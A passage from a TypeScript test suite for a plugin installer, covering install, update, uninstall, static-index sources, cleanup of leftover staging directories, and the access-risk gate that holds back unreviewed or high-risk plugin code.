    const git = fakeGit({ commit: 'e'.repeat(40), files: { 'README.md': '# nothing here' } });

    const error = await installer({ sources: { git: git.acquirer } })
      .install('github:acme/empty')
      .catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginInvalidError);
    expect((error as Error).message).toContain('runs no build scripts');
    expect(entries()).toEqual([]);
  });

  it('installAll of a single plugin is the same as install', async () => {
    const git = fakeGit({
      commit: 'f'.repeat(40),
      files: { 'index.js': QUIET },
      pkg: { name: 'one' },
    });

    const plugins = await installer({ sources: { git: git.acquirer } }).installAll(
      'github:acme/one'
    );

    expect(plugins).toHaveLength(1);
    expect(plugins[0].name).toBe('one');
  });
});

describe('inspect', () => {
  it('gives the access report of the one plugin a source is, without installing', async () => {
    const git = fakeGit({
      commit: 'a'.repeat(40),
      files: { 'index.js': HOSTILE },
      pkg: { name: 'risky' },
    });
    const streams = quietIo();

    const seen = await installer({ sources: { git: git.acquirer }, io: streams.io }).inspect(
      'github:acme/risky'
    );

    expect(seen.name).toBe('risky');
    expect(seen.report?.risk).toBe('high');
    expect(seen.candidates).toEqual([]);
    expect(streams.said()).toBe('');
    expect(entries()).toEqual([]);
  });

  it('lists the plugins a source holds', async () => {
    const git = fakeGit({
      commit: 'a'.repeat(40),
      files: {
        'packages/a/index.js': QUIET,
        'packages/a/package.json': JSON.stringify({ name: 'a', description: 'First' }),
        'packages/b/index.js': QUIET,
        'packages/b/package.json': JSON.stringify({ name: 'b' }),
      },
    });

    const seen = await installer({ sources: { git: git.acquirer } }).inspect('github:acme/many');

    expect(seen.candidates).toEqual([
      { name: 'a', subdir: 'packages/a', version: undefined, description: 'First' },
      { name: 'b', subdir: 'packages/b', version: undefined, description: undefined },
    ]);
    expect(seen.report).toBeUndefined();
  });
});

describe('already installed', () => {
  it('refuses to replace a plugin without force', async () => {
    const source = join(tempDir, 'greet');
    writePlugin(source, { 'index.js': QUIET }, { name: 'greet' });
    const target = installer();
    await target.install({ type: 'local', dir: source });

    const error = await target.install({ type: 'local', dir: source }).catch((e: unknown) => e);

    expect(error).toBeInstanceOf(PluginAlreadyInstalledError);
    expect((error as PluginAlreadyInstalledError).name).toBe('greet');
    expect((error as Error).message).toContain('pass force');
  });

  it('does not fetch first when the name says it is installed', async () => {
    const source = join(tempDir, 'greet');
    writePlugin(source, { 'index.js': QUIET }, { name: 'greet' });
    const target = installer();
    await target.install({ type: 'local', dir: source });
    const git = fakeGit({
      commit: 'a'.repeat(40),
      files: { 'index.js': QUIET },
      pkg: { name: 'greet' },
    });

    await expect(
      installer({ sources: { git: git.acquirer } }).install({
        type: 'git',
        url: 'https://github.com/acme/greet',
        name: 'greet',
      })
    ).rejects.toBeInstanceOf(PluginAlreadyInstalledError);
    expect(git.calls).toHaveLength(0);
  });

  it('force replaces it: the old files are gone', async () => {
    const source = join(tempDir, 'greet');
    writePlugin(source, { 'index.js': QUIET, 'old.txt': 'old' }, { name: 'greet' });
    const target = installer();
    await target.install({ type: 'local', dir: source });
    writeFiles(source, { 'index.js': `${QUIET}// new` });
    rmSync(join(source, 'old.txt'));

    const plugin = await target.install({ type: 'local', dir: source }, { force: true });

    expect(existsSync(join(plugin.path, 'old.txt'))).toBe(false);
    expect(readFileSync(join(plugin.path, 'index.js'), 'utf8')).toBe(`${QUIET}// new`);
    expect((await target.list()).map((p) => p.name)).toEqual(['greet']);
  });
});

describe('update', () => {
  it('installs the recorded source again and says whether anything changed', async () => {
    const state = { commit: '1'.repeat(40), files: { 'index.js': QUIET }, pkg: { name: 'tools' } };
    const git = fakeGit(state);
    const target = installer({ sources: { git: git.acquirer } });
    await target.install('github:acme/tools');

    state.commit = '2'.repeat(40);
    const first = await target.update('tools');
    expect(first.changed).toBe(true);
    expect(first.plugin.resolved.commit).toBe('2'.repeat(40));
    expect(first.previous.resolved.commit).toBe('1'.repeat(40));

    const second = await target.update('tools');
    expect(second.changed).toBe(false);
  });

  it('moves on from the commit that was recorded to whatever the source has now', async () => {
    const git = fakeGit({
      commit: '1'.repeat(40),
      files: { 'index.js': QUIET },
      pkg: { name: 'tools' },
    });
    const target = installer({ sources: { git: git.acquirer } });
    await target.install('github:acme/tools@v1');

    await target.update('tools');

    expect(git.calls[1].ref).toBe('v1');
  });

  it('an update is new code: it goes through the gate again', async () => {
    const state = { commit: '1'.repeat(40), files: { 'index.js': QUIET }, pkg: { name: 'tools' } };
    const git = fakeGit(state);
    const target = installer({ sources: { git: git.acquirer } });
    await target.install('github:acme/tools');

    state.files = { 'index.js': HOSTILE };
    state.commit = '2'.repeat(40);

    await expect(target.update('tools')).rejects.toBeInstanceOf(
      PluginAccessConfirmationRequiredError
    );
    expect(readFileSync(join(pluginsDir, 'tools', 'index.js'), 'utf8')).toBe(QUIET);
  });

  it('for a local plugin, changed means the files differ, not the version', async () => {
    const source = join(tempDir, 'greet');
    writePlugin(source, { 'index.js': QUIET }, { name: 'greet', version: '1.0.0' });
    const target = installer();
    await target.install({ type: 'local', dir: source });

    const same = await target.update('greet');
    expect(same.changed).toBe(false);

    writeFiles(source, { 'lib/new.js': '// added' });
    const other = await target.update('greet');
    expect(other.changed).toBe(true);
    expect(other.plugin.version).toBe('1.0.0');
    expect(existsSync(join(other.plugin.path, 'lib', 'new.js'))).toBe(true);
  });

  it('needs something to update', async () => {
    await expect(installer().update('nope')).rejects.toBeInstanceOf(PluginNotInstalledError);
  });

  it('a listing\u2019s review does not carry over', async () => {
    const git = fakeGit({
      commit: '1'.repeat(40),
      files: { 'index.js': WRITER },
      pkg: TOOLS,
    });
    const target = installer({ sources: { git: git.acquirer } });
    await target.install({
      type: 'index',
      index: [listed({ reviewed: true })],
      name: 'tools',
    });

    // the same code, no longer reviewed: medium risk now needs an answer
    await expect(target.update('tools')).rejects.toBeInstanceOf(
      PluginAccessConfirmationRequiredError
    );
  });
});

describe('uninstall, list, get, isInstalled', () => {
  it('removes the directory and the record', async () => {
    const source = join(tempDir, 'greet');
    writePlugin(source, { 'index.js': QUIET }, { name: 'greet' });
    const target = installer();
    await target.install({ type: 'local', dir: source });

    await target.uninstall('greet');

    expect(existsSync(join(pluginsDir, 'greet'))).toBe(false);
    expect(await target.list()).toEqual([]);
    expect(await target.isInstalled('greet')).toBe(false);
  });

  it('only removes what is installed, and only inside the plugins directory', async () => {
    const target = installer();
    writePlugin(join(tempDir, 'elsewhere'), { 'index.js': QUIET });

    await expect(target.uninstall('nope')).rejects.toBeInstanceOf(PluginNotInstalledError);
    // only names the manifest recorded are ever removed: this is simply not installed
    await expect(target.uninstall('../elsewhere')).rejects.toBeInstanceOf(PluginNotInstalledError);
    expect(existsSync(join(tempDir, 'elsewhere', 'index.js'))).toBe(true);
  });

  it('lists what the manifest records, for a new installer on the same directory too', async () => {
    writePlugin(join(tempDir, 'a'), { 'index.js': QUIET }, { name: 'a' });
    writePlugin(join(tempDir, 'b'), { 'index.js': QUIET }, { name: 'b' });
    await installer().install({ type: 'local', dir: join(tempDir, 'a') });
    await installer().install({ type: 'local', dir: join(tempDir, 'b') });

    const again = installer();
    expect((await again.list()).map((p) => p.name).sort()).toEqual(['a', 'b']);
    expect((await again.get('a'))?.path).toBe(join(pluginsDir, 'a'));
    expect(await again.isInstalled('b')).toBe(true);
    expect(await again.isInstalled('nope')).toBe(false);
    expect((await again.get('a'))?.installedAt).toMatch(/^\d{4}-\d{2}-\d{2}T/);
  });

  it('finds a plugin by its scoped name too', async () => {
    writePlugin(join(tempDir, 'x'), { 'index.js': QUIET }, { name: '@acme/tools' });
    await installer().install({ type: 'local', dir: join(tempDir, 'x') });

    expect(await installer().isInstalled('@acme/tools')).toBe(true);
  });

  it('two installs at once both end up in the manifest', async () => {
    writePlugin(join(tempDir, 'a'), { 'index.js': QUIET }, { name: 'a' });
    writePlugin(join(tempDir, 'b'), { 'index.js': QUIET }, { name: 'b' });
    const target = installer();

    await Promise.all([
      target.install({ type: 'local', dir: join(tempDir, 'a') }),
      target.install({ type: 'local', dir: join(tempDir, 'b') }),
    ]);

    expect((await target.list()).map((p) => p.name).sort()).toEqual(['a', 'b']);
  });
});

describe('install from a static index', () => {
  const git = () => fakeGit({ commit: '9'.repeat(40), files: { 'index.js': WRITER }, pkg: TOOLS });

  it('follows the entry to its source and records that source', async () => {
    const kind = git();

    const plugin = await installer({ sources: { git: kind.acquirer } }).install(
      {
        type: 'index',
        index: [listed({ ref: 'v2', permissions: ['filesystem-write'] })],
        name: 'tools',
      },
      { yes: true }
    );

    // the listing's name is the plugin's name, and the listing itself is not what is recorded
    expect(plugin.source).toEqual({
      type: 'git',
      url: 'https://github.com/acme/tools',
      ref: 'v2',
      name: 'tools',
    });
    expect(kind.calls[0].ref).toBe('v2');
  });

  it("the listing's name is the plugin's name, whatever its package is called", async () => {
    // the name is the listing's own: a command's namespace, never read off the package
    const kind = fakeGit({
      commit: '9'.repeat(40),
      files: { 'index.js': QUIET },
      pkg: { name: '@acme/site-plugin-hub', version: LISTED.version },
    });
    const target = installer({ sources: { git: kind.acquirer } });

    const plugin = await target.install({
      type: 'index',
      index: [listed({ name: 'hub' })],
      name: 'hub',
    });

    expect(plugin.name).toBe('hub');
    expect(plugin.packageName).toBe('@acme/site-plugin-hub');
    expect(plugin.path).toBe(join(pluginsDir, 'hub'));
    expect(existsSync(join(pluginsDir, 'hub', 'index.js'))).toBe(true);
    expect((await target.get('hub'))?.packageName).toBe('@acme/site-plugin-hub');
    expect(entries()).toEqual(['.installed-plugins.json', 'hub']);
  });

  it('a reviewed entry that is merely medium risk is disclosed, not asked', async () => {
    const streams = quietIo();

    const plugin = await installer({ sources: { git: git().acquirer }, io: streams.io }).install({
      type: 'index',
      index: [listed({ reviewed: true })],
      name: 'tools',
    });

    expect(plugin.name).toBe('tools');
    expect(streams.said()).toContain('"tools" is reviewed');
  });

  it('the same entry unreviewed needs an answer', async () => {
    await expect(
      installer({ sources: { git: git().acquirer } }).install({
        type: 'index',
        index: [listed()],
        name: 'tools',
      })
    ).rejects.toBeInstanceOf(PluginAccessConfirmationRequiredError);
  });

  it('a review never waives high risk', async () => {
    const hostile = fakeGit({
      commit: '9'.repeat(40),
      files: { 'index.js': HOSTILE },
      pkg: TOOLS,
    });

    await expect(
      installer({ sources: { git: hostile.acquirer } }).install({
        type: 'index',
        index: [listed({ reviewed: true })],
        name: 'tools',
      })
    ).rejects.toBeInstanceOf(PluginAccessConfirmationRequiredError);
  });

  it('the entry\u2019s permissions are what the report holds the code against', async () => {
    const error = await installer({ sources: { git: git().acquirer } })
      .install({
        type: 'index',
        index: [listed({ permissions: ['network'] })],
        name: 'tools',
      })
      .catch((e: unknown) => e);

    const report = (error as PluginAccessConfirmationRequiredError).report;
    expect(report.declared).toEqual(['network']);
    expect(report.undeclared).toEqual(['filesystem-write']);
  });

  it('names what the index has when the entry is not there', async () => {
    const error = await installer({ sources: { git: git().acquirer } })
      .install({
        type: 'index',
        index: [
          listed(),
          {
            name: 'docs',
            version: '1.0.0',
            repo: 'https://github.com/acme/docs',
            path: '.',
            ref: 'v1',
          },
        ],
        name: 'nope',
      })
      .catch((e: unknown) => e);

    expect(error).toMatchObject({ name: 'PluginNotFoundError' });
    expect((error as Error).message).toContain('It lists: tools, docs.');
    expect(entries()).toEqual([]);
  });

  it('the shorthand index:<file>#<name> reads a file', async () => {
    const file = join(tempDir, 'index.json');
    writeFileSync(file, JSON.stringify({ version: 1, updated: UPDATED, plugins: [listed()] }));

    const plugin = await installer({ sources: { git: git().acquirer }, yes: true }).install(
      `index:${file}#tools`
    );

    expect(plugin.name).toBe('tools');
  });

  it('loadIndex reads an index without installing anything', async () => {
    const found = await installer().loadIndex([listed()]);
    expect(found).toEqual([
      {
        name: 'tools',
        version: '1.2.3',
        source: { type: 'git', url: LISTED.repo, ref: 'v1.2.3' },
      },
    ]);
    expect(entries()).toEqual([]);
  });

  it('readIndex gives the whole index — the time it last changed included', async () => {
    const document = await installer().readIndex({
      version: 1,
      updated: UPDATED,
      plugins: [listed()],
    });
    expect(document).toEqual({
      version: 1,
      updated: UPDATED,
      plugins: [
        {
          name: 'tools',
          version: '1.2.3',
          source: { type: 'git', url: LISTED.repo, ref: 'v1.2.3' },
        },
      ],
    });
    expect(entries()).toEqual([]);
  });

  it('an index that breaks the format refuses the install before anything is fetched', async () => {
    const kind = git();
    const bare = { plugins: [listed()] };

    const error = await installer({ sources: { git: kind.acquirer } })
      .install({ type: 'index', index: bare, name: 'tools' })
      .catch((e: unknown) => e);

    expect(error).toMatchObject({ name: 'PluginSourceError' });
    expect((error as Error).message).toMatch(/does not say which format it is/);
    expect(kind.calls).toEqual([]);
    expect(entries()).toEqual([]);
  });
});

describe('what is left behind', () => {
  it('a staging directory a killed install left is removed, a recent one is not', async () => {
    mkdirSync(pluginsDir, { recursive: true });
    const old = join(pluginsDir, '.incoming.staging-0a0b0c');
    mkdirSync(old);
    const recent = join(pluginsDir, '.incoming.staging-0d0e0f');
    mkdirSync(recent);
    const twoHoursAgo = new Date(Date.now() - 2 * 60 * 60 * 1000);
    writeFileSync(join(old, 'half.js'), 'x');
    utimesSync(old, twoHoursAgo, twoHoursAgo);

    writePlugin(join(tempDir, 'greet'), { 'index.js': QUIET }, { name: 'greet' });
    await installer().install({ type: 'local', dir: join(tempDir, 'greet') });

    expect(existsSync(old)).toBe(false);
    expect(existsSync(recent)).toBe(true);
  });

  it('a source kind that throws leaves no staging directory and no manifest entry', async () => {
    const broken: SourceAcquirer<GitSource> = async () => {
      throw new Error('wire fell out');
    };

    await expect(
      installer({ sources: { git: broken } }).install('github:acme/broken')
    ).rejects.toThrow('wire fell out');
    expect(entries()).toEqual([]);
  });

  it('progress is reported phase by phase', async () => {
    writePlugin(join(tempDir, 'greet'), { 'index.js': QUIET }, { name: 'greet' });
    const phases: string[] = [];

    await installer({
      onProgress: (event) => phases.push(event.phase),
    }).install({ type: 'local', dir: join(tempDir, 'greet') });

    expect(phases).toEqual(['acquire', 'verify', 'gate', 'place']);
  });
});

describe('source kinds are handed the context they were promised', () => {
  it('stagingDir is empty and beside the plugins; workDir is separate; bins are the installer\u2019s', async () => {
    let seen: {
      stagingListing: string[];
      stagingInside: boolean;
      workInside: boolean;
      workExists: boolean;
      bins: { git: string; npm: string };
      timeoutMs: number;
      run: unknown;
    } | null = null;
    const probe: SourceAcquirer<PluginSource> = async (_source, context) => {
      seen = {
        stagingListing: readdirSync(context.stagingDir),
        stagingInside: context.stagingDir.startsWith(pluginsDir),
        workInside: context.workDir.startsWith(pluginsDir),
        workExists: existsSync(context.workDir),
        bins: context.bins,
        timeoutMs: context.timeoutMs,
        run: context.run,
      };
      writePlugin(context.stagingDir, { 'index.js': QUIET }, { name: 'probe' });
    };

    await installer({
      sources: { probe },
      gitBin: '/opt/bin/git',
      npmBin: '/opt/bin/npm',
      timeoutMs: 1234,
    }).install('probe:x');

    expect(seen!.stagingListing).toEqual([]); // empty before the kind filled it
    expect(seen!.stagingInside).toBe(true);
    expect(seen!.workInside).toBe(true);
    expect(seen!.workExists).toBe(true);
    expect(seen!.bins).toEqual({ git: '/opt/bin/git', npm: '/opt/bin/npm' });
    expect(seen!.timeoutMs).toBe(1234);
    expect(typeof seen!.run).toBe('function');
    expect(entries()).toEqual(['.installed-plugins.json', 'probe']); // the staging root is gone
  });
});

describe('shorthands that begin with a built-in kind\u2019s name', () => {
  it('git:// is a remote even though "git" is a kind the installer knows', async () => {
    const git = fakeGit({
      commit: '1'.repeat(40),
      files: { 'index.js': QUIET },
      pkg: { name: 'tools' },
    });

    const seen = await installer({ sources: { git: git.acquirer } }).inspect(
      'git://git.example.com/acme/plugins.git'
    );

    expect(seen.name).toBe('tools');
    expect(git.calls[0].url).toBe('git://git.example.com/acme/plugins.git');
  });
});
